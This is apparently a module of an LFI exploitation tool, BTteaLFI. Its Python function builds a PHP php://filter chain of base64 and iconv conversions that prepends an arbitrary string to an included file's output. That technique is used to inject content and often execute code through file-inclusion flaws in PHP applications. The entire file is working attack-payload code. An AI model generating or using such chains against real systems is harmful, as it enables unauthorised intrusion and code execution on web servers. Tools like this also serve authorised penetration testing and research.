# BTteaLFI
# Copyright (C) 2024-2027 BTtea
#
# This file is licensed under GPLv2. See LICENSE.txt for details.

import os
from base64 import b64encode

_ICONV_DIR = os.path.join(
    os.path.dirname(os.path.dirname(os.path.abspath(__file__))),
    'data', 'iconv')


def build_iconv_chain(marker_string):
    """Build a php://filter iconv chain that prepends marker_string to the output."""
    b64_payload = b64encode(marker_string.encode('utf-8')).decode('utf-8').rstrip('=')
    filters = "convert.base64-encode|convert.base64-encode|convert.base64-encode|convert.iconv.utf-8.utf-7|"
    for c in reversed(b64_payload):
        hex_code = format(ord(c), 'x')
        with open(os.path.join(_ICONV_DIR, hex_code)) as f:
            filters += f.read().strip() + '|'
        filters += 'convert.base64-decode|convert.base64-encode|convert.iconv.utf-8.utf-7|'
    filters += 'convert.base64-decode'
    return f'php://filter/{filters}/resource='
